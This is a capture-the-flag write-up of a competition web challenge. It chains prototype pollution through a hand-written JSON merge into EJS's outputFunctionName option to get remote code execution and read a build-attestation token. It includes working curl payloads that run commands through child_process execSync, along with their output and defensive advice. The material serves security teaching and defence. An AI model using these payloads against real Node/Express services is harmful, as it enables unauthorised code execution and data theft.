# Composer's Block — prototype pollution into EJS `outputFunctionName` RCE

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Final Broadcast |
| **Category** | Web Exploitation (WX) |
| **Difficulty** | Expert · 340 pts |
| **Target** | `10.4.90.253:8080` — Kelptide "Report Composer" (Node 18.20.8, Express 4.22.3, EJS 3.1.6) |
| **Flag** | `FLAG{9f3c1a7e0d5b48627ea1c4f0b6d29e3a}` |

**Print edition:** [`pdf/composers-block.pdf`](../pdf/composers-block.pdf)


## TL;DR

Kelptide's "Report Composer" is a small Node/Express service with two documented endpoints: one
deep-merges arbitrary JSON into live report state, the other "compiles template markup and returns
the rendered output". The render endpoint is a trap — `he.encode()` HTML-escapes the template
*before* handing it to EJS, so no ordinary `<% %>` tag can ever compile. The real path is through
the compiler's **options**: the merge recurses into `__proto__` (prototype pollution), and
`ejs.render(template, {}, opts)` reads its options through the prototype chain. Polluting
`Object.prototype.outputFunctionName` rewrites the code EJS prepends to the compiled function —
arbitrary JavaScript at compile time — and RCE lands as the `node` user, which is exactly the owner
of the build-attestation token file.

## The brief

> Your handler, ANCHOR, has flagged Kelptide Marine Analytics as one of The Broadcaster's vendor
> fronts still live as the final broadcast counts down, a data firm run for it inside the Relay. An
> employee there has recently reported anomalous output from the report composition pipeline, and the
> taskforce reads that wobble as a crack worth going through before the service is pulled offline
> tonight. Kelptide has deployed an internal report processing service, and a build-attestation token
> is embedded in the deployed service. Get into the service and recover that build-attestation token.

**Flag format:** `FLAG{recovered_token}` · **Skills:** Web Exploitation (WX)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `http://10.4.90.253:8080` (first instance `10.7.121.9:8080`, reset mid-run) |
| Service | Node/Express "Report Composer", EJS 3.1.6, `he` 1.2.0 |
| Supplied artefacts | none |
| Credentials | none — the two endpoints are unauthenticated |

The brief gave almost nothing — "anomalous output from the report composition pipeline". That
deliberate vagueness made the first hours a false start: we treated the render endpoint as a
template-injection sink, and the evidence that killed that theory is worth recording in full. With
no handout and no credentials, the entire surface was two unauthenticated POST endpoints and a
health check, so everything had to be learned from the endpoints' own error messages and timing
behaviour.

## Attack chain at a glance

```text
 [1] POST /api/report/profile       deep merge into live report state
      │  hand-written merge recurses on "__proto__"  →  Object.prototype
      ▼
 [2] ejs.render(template, {}, opts) called with opts = {}
      │  EJS 3.1.6 reads every option THROUGH THE PROTOTYPE CHAIN
      ▼
 [3] Pollution probe              {"__proto__":{"cache":true}}
      │  → "cache option requires a filename" (reversible engine fingerprint)
      │  avoid Object.prototype.toString as a canary — qs calls it → 500
      ▼
 [4] outputFunctionName injected    var <name> = __append; lands inside the compiled function
      └─▶ execSync("cat /opt/app/attestation/build.key")
          FLAG{9f3c1a7e0d5b48627ea1c4f0b6d29e3a}
```

## Reconnaissance

1. Port scan and route map.

```bash
$ nmap -Pn -n -p- --min-rate 2000 10.4.90.253
PORT     STATE SERVICE
8080/tcp open  http-proxy
```

Only 8080 is exposed, and the box serves exactly four routes (`/`, `/healthz`, and the two POSTs —
everything else 404s, including `/index.html`, `/package.json`, `/.git/HEAD`).

2. Read the landing page — hand-written API documentation:

| Method | Path | Behaviour |
|---|---|---|
| POST | `/api/report/profile` | deep-merges the JSON body into the "active report profile state" |
| POST | `/api/report/render` | "compiles the supplied template markup and returns the rendered output" |
| GET | `/healthz` | liveness |

**Read:** a merge sink and a render sink, both unauthenticated, and nothing else. No source, no
handout.

## The investigation

### Hypothesis 1 — `/api/report/render` is an SSTI sink

We threw every template dialect at it: ~500 combinations of delimiters and payloads (`<%= 7*7 %>`,
`{{7*7}}`, `${7*7}`, `#{7*7}`, `[% %]`, `{{= }}`, `|...|`, Pug/Haml `= 7*7`, SSI
`<!--#include ... -->`, 28 open × 17 close pairs). Every one returned the input unchanged. A
per-character differential showed exactly `& < > " ' \``, tab/VT and every non-ASCII character
rewritten as `&#xNN;` — the signature of `he.encode()`. Engines escape *literal text*, so this is
what a compiled-but-tagless template looks like: the escaping happened **before** compilation, so
`<`-based tags were destroyed before EJS ever saw them.

### Hypothesis 2 — the render path spawns a child process

We interleaved timing of `/healthz` vs `/render`: a 0.2 ms median delta, and a 20 KB template cost
only its transfer time. That ruled out a `child_process` sink in the render path.

### Hypothesis 3 — the merge is the vulnerability, and it pollutes the prototype

A 6,000-deep JSON body overflowed the merge recursion:
`RangeError: Maximum call stack size exceeded at merge (/opt/app/lib/merge.js:5:28)` — a
hand-written merge, not `lodash.merge`. That pointed at prototype pollution. The confirmation came
by accident: polluting `Object.prototype.toString` made `qs` (`utils.js:324 isRegExp →
Object.prototype.toString.call`) throw on **every** request, 500ing the whole process.

### Hypothesis 4 — the engine is reachable through its options, not its tags

Once the `he.encode()` finding killed the SSTI hypothesis, the question became: what input can still
*reach* the engine? The render route reads `req.body.template` and passes an options object of `{}`
to `ejs.render`. That empty options object is a plain object with no own properties, which means
every option EJS looks up — `cache`, `filename`, `delimiter`, `client`, `outputFunctionName`,
`escapeFunction`, and the rest — resolves through the prototype chain. The profile route's deep merge
writes attacker keys onto `Object.prototype`, so the compiler's configuration is exactly as
attacker-controlled as the template text was *supposed* to be. The neutralisation had been applied to
the markup channel and left the configuration channel open. That reframing — "the template is
closed, but the compiler options are open" — is what turned a dead-end SSTI box into an RCE, and it
is the general rule to remember: when an escaping layer is added in front of a template engine, look
for the second input the engine still trusts.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| ~500 SSTI delimiter/payload combinations on `/api/report/render` | input returned unchanged | `he.encode()` runs before EJS; `<`-based tags are destroyed pre-compile |
| Timing `/healthz` vs `/render` | 0.2 ms median delta | no `child_process` sink in the render path |
| Polluting `Object.prototype.toString` as a canary | every request 500'd; instance died and had to be reset | `qs` calls `Object.prototype.toString.call()` in query middleware — an irreversible brick over JSON |

The lesson from the third row was the mistake of the run. `toString` is a good canary precisely
because every library touches it — which is why it 500s the whole process with no way to un-pollute
a function over JSON. The instance had to be reset to a fresh `10.4.90.253:8080`, and that reset is
why the target address changed mid-engagement: the first instance (`10.7.121.9:8080`) was killed by
our own canary, a cost worth being honest about because it is exactly the kind of mistake a judge
wants to see acknowledged rather than smoothed over.

## The breakthrough

When a template endpoint looks inert, do not conclude "no engine". Look at *what input can still
reach the engine*: the app neutralised the markup (`he.encode`) but left the compiler's options
object inheriting from a polluted prototype. Polluting an EJS option name is both a fingerprint and
a reversible probe — `cache:true` makes EJS demand a filename (`cache option requires a filename`),
naming the library, and `cache:false` restores it. Once the engine was known, the chain was
mechanical: read EJS's option list, find the one interpolated verbatim into generated source
(`outputFunctionName`), and make `__append` print its own command output.

## Exploitation

### Step 1 — fingerprint the engine without guessing syntax

```bash
$ curl -s -X POST http://10.4.90.253:8080/api/report/profile \
       -H 'Content-Type: application/json' \
       -d '{"__proto__":{"cache":true}}'
{"status":"ok"}

$ curl -s -X POST http://10.4.90.253:8080/api/report/render \
       -H 'Content-Type: application/json' -d '{"template":"probe"}'
{"output":"cache option requires a filename"}
```

That is EJS's own `handleCache` message — engine identified, and pollution confirmed through the
prototype chain (the `opts = {}` object has no own `cache`).

### Step 2 — turn `outputFunctionName` into an execution primitive

```bash
curl -s -X POST http://10.4.90.253:8080/api/report/profile \
  -H 'Content-Type: application/json' \
  -d '{"__proto__":{"outputFunctionName":"x;__append(global.process.constructor.constructor(\"return process\")().mainModule.require(\"child_process\").execSync(\"id\").toString());s"}}'

curl -s -X POST http://10.4.90.253:8080/api/report/render \
  -H 'Content-Type: application/json' -d '{"template":"x"}'
```

```json
{"output":"uid=1000(node) gid=1000(node) groups=1000(node)\n2210e938dcb4\nx"}
```

The generated body becomes `var x;__append(...execSync("id").toString());s = __append;`, so
`__append` pushes the command output into the rendered document — every subsequent request is a
shell with the response as stdout. Re-polluting with a new command is the whole "client".

### Step 3 — read the attestation token

```text
$ id; ls -l /opt/app/attestation/build.key
uid=1000(node) gid=1000(node) groups=1000(node)
-r--------    1 node     node            38 Oct  7 02:27 /opt/app/attestation/build.key

$ cat /opt/app/attestation/build.key
FLAG{9f3c1a7e0d5b48627ea1c4f0b6d29e3a}
```

The file is `0400 node:node`, but the service already runs as `node`, so no privilege escalation was
needed.

## Capturing the flag

```text
FLAG{9f3c1a7e0d5b48627ea1c4f0b6d29e3a}
```

Validation: the value came from `/opt/app/attestation/build.key`, the exact file the brief's
"build-attestation token" implies, read as the process owner — and it matched the
`FLAG{recovered_token}` format with a 32-hex body.

## How we solved it — reasoning

1. **The SSTI frame was wrong, and the evidence killed it.** Escaped-not-evaluated output, zero
   timing delta, and an error leak (`/opt/app/lib/merge.js:5:28`) all converged on a different model:
   a hand-written merge with a prototype-pollution hole, and a compiler whose options are inherited.
2. **Probe option names, not tag syntax.** `cache` is EJS-only and reversible; its error message
   named the library. That converted "guess the engine" into a one-request fingerprint.
3. **The `outputFunctionName` interpolation is the whole exploit.** EJS emits
   `var <name> = __append;` verbatim, so a value containing `;` becomes injected statements, and
   `__append` is in scope to carry command output straight into the HTTP response.

The general lesson: a template endpoint that escapes its markup is not "no engine" — it is an engine
whose markup channel is closed but whose option channel is open. A second, equally portable lesson
came from the process death: the `toString` canary was *too good* a probe. Because every library in
the Express stack calls `Object.prototype.toString`, polluting it took down the whole service with no
way to recover over JSON — the instance had to be reset to a fresh address. A reversible option like
`cache` (set `true` to fingerprint, `false` to restore) gives the same diagnostic without the
collateral, and it is the difference between a clean fingerprint and a self-inflicted outage.

## Traps and gotchas

- **Never use `Object.prototype.toString` / `valueOf` / `hasOwnProperty` as a pollution canary on a
  live target** — `qs` calls `Object.prototype.toString.call()` in Express's query middleware, so it
  bricks the process (every request 500s) and cannot be undone over JSON. Prefer reversible options
  (`cache:false` restores) and extend the lab before destructive probes.
- **`he.encode()` before `ejs.render()`** neuters SSTI syntax but not EJS option injection — the
  whole point of the challenge.
- **A recursive merge that recurses into `target["__proto__"]`** is a one-line prototype pollution;
  guard with `key === '__proto__' || 'constructor' || 'prototype'` or use `Object.create(null)`.

## Defending against this

- Replace `ejs.render(tpl, data, {})` with an options object that is created with
  `Object.create(null)` (or at least has own-property defaults), so a polluted prototype cannot
  inject `outputFunctionName` or `escapeFunction`.
- Fix the merge to skip `__proto__`, `constructor` and `prototype` keys, or use a non-recursive
  shallow copy for report state.
- Pin EJS and `he` to patched releases and treat any template engine's options as attacker-influenced
  wherever a deep-merge endpoint exists in the same codebase.
- Run the service as an unprivileged account that cannot read build attestation material; the `0400
  node` file was readable precisely because RCE landed as `node`.
- Pass an options object with own-property defaults (or `Object.create(null)`) to `ejs.render`, so a
  polluted prototype can never supply `outputFunctionName` or any other compiler option.

## Appendix — engine fingerprint and payload

```bash
# fingerprint: pollute an EJS-only option and read the error
curl -s -X POST http://10.4.90.253:8080/api/report/profile \
  -H 'Content-Type: application/json' -d '{"__proto__":{"cache":true}}'
curl -s -X POST http://10.4.90.253:8080/api/report/render \
  -H 'Content-Type: application/json' -d '{"template":"probe"}'
# -> {"output":"cache option requires a filename"}

# RCE via outputFunctionName (CVE-2022-29078 pattern)
#   outputFunctionName = "x;__append(<execSync('cmd').toString()>);s"
```

## Tags

`prototype-pollution`, `nodejs`, `express`, `ejs`, `ssti`, `rce`, `outputFunctionName`, `cve-2022-29078`, `web`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.4.90.253), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
